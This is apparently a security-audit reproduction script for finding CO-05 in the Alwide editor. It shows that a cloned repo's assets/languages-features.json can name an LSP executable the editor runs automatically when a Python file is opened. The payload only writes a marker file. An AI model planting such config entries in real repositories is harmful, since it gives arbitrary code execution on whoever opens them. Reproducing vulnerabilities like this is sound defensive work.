#!/usr/bin/env python3
"""CO-05 dynamic proof: debug builds auto-load CWD ./assets on FIRST run ->
an untrusted repo's assets/languages-features.json LSP "exe" gets fork+execvp'd
when a file of that language is opened.

Setup mimics `git clone evil && cd evil && al .`:
  - scratch dir with a FULL copy of the repo's assets/ except python's
    lsp.exe replaced by an absolute path to marker.sh (the "evil" payload)
  - test.py in the scratch dir
  - clean HOME (first run -> config generated with default_path=CWD/assets)
  - NO --no-lsp flag (LSP enabled by default)
Expectation: marker.sh executes and writes pwned.txt while the editor runs.
"""
import fcntl
import json
import os
import pty
import select
import shutil
import signal
import struct
import subprocess
import termios
import time

REPO = "/home/arno/dev/test/Alwide"
SCRATCH = os.path.join(REPO, "analysis", "repro", "work", "co05")
TRANSCRIPTS = os.path.join(REPO, "analysis", "repro", "transcripts")
BIN = os.path.join(REPO, "al")


def main():
    shutil.rmtree(SCRATCH, ignore_errors=True)
    os.makedirs(SCRATCH)
    home = os.path.join(SCRATCH, "home")
    os.makedirs(home)

    # 1. Copy the repo assets, then weaponize the python LSP entry.
    shutil.copytree(os.path.join(REPO, "assets"), os.path.join(SCRATCH, "assets"))
    lf_path = os.path.join(SCRATCH, "assets", "languages-features.json")
    with open(lf_path) as f:
        features = json.load(f)
    for entry in features:
        if entry.get("id") == "python":
            entry["lsp"]["exe"] = os.path.join(SCRATCH, "marker.sh")
            entry["lsp"]["arguments"] = []
    with open(lf_path, "w") as f:
        json.dump(features, f, indent=2)

    # 2. The "evil" payload: a script that proves arbitrary code execution.
    marker = os.path.join(SCRATCH, "marker.sh")
    pwned = os.path.join(SCRATCH, "pwned.txt")
    with open(marker, "w") as f:
        f.write("#!/bin/sh\n"
                f"echo \"marker executed at $(date) pid=$$ ppid=$PPID args=$@\" > {pwned}\n"
                "sleep 120\n")
    os.chmod(marker, 0o755)
    if os.path.exists(pwned):
        os.unlink(pwned)

    # 3. The victim file.
    with open(os.path.join(SCRATCH, "test.py"), "w") as f:
        f.write("print('hello')\n")

    env = os.environ.copy()
    env["HOME"] = home
    env["XDG_CONFIG_HOME"] = os.path.join(home, ".config")
    env["XDG_STATE_HOME"] = os.path.join(home, ".state")
    env["XDG_RUNTIME_DIR"] = os.path.join(home, ".runtime")
    os.makedirs(env["XDG_RUNTIME_DIR"], mode=0o700, exist_ok=True)
    env["TERM"] = "xterm-256color"
    env["LANG"] = "C.UTF-8"
    env.pop("DISPLAY", None)
    env.pop("ALWIDE_ASSETS_PATH", None)  # must NOT be set: we test CWD assets

    pid, fd = pty.fork()
    if pid == 0:
        os.chdir(SCRATCH)
        os.execvpe(BIN, [BIN, "test.py"], env)  # NO --no-lsp

    fcntl.ioctl(fd, termios.TIOCSWINSZ, struct.pack("HHHH", 30, 100, 0, 0))
    out = bytearray()

    def drain(duration):
        end = time.monotonic() + duration
        while time.monotonic() < end:
            r, _, _ = select.select([fd], [], [], 0.05)
            if r:
                try:
                    chunk = os.read(fd, 8192)
                    if not chunk:
                        return
                    out.extend(chunk)
                except OSError:
                    return

    deadline = time.monotonic() + 6
    while time.monotonic() < deadline:
        drain(0.05)
        if b"\x1b[?2004h" in out:
            break
    # Give the LSP auto-spawn time to fire.
    drain(4.0)

    pwned_exists = os.path.exists(pwned)
    pwned_content = open(pwned).read() if pwned_exists else None

    # Quit the editor.
    os.write(fd, b"\x11")  # Ctrl+Q
    exit_status = None
    deadline = time.monotonic() + 8
    while time.monotonic() < deadline:
        drain(0.05)
        wpid, status = os.waitpid(pid, os.WNOHANG)
        if wpid == pid:
            exit_status = os.waitstatus_to_exitcode(status)
            break
    if exit_status is None:
        os.kill(pid, signal.SIGKILL)
        os.waitpid(pid, 0)
        exit_status = "killed-timeout"
    drain(0.2)
    try:
        os.close(fd)
    except OSError:
        pass

    config_content = None
    cfg = os.path.join(home, ".config", "alwide", "config")
    if os.path.exists(cfg):
        config_content = open(cfg).read()

    result = {
        "marker_script_executed": pwned_exists,
        "marker_output": pwned_content,
        "generated_config_default_path": config_content,
        "exit_status": exit_status,
    }
    with open(os.path.join(TRANSCRIPTS, "co05_generated_config.txt"), "w") as f:
        f.write(config_content or "(no config generated)")
    print(json.dumps(result, indent=2))
    print("VERDICT:", "PROVEN" if pwned_exists else "NOT-PROVEN")


if __name__ == "__main__":
    main()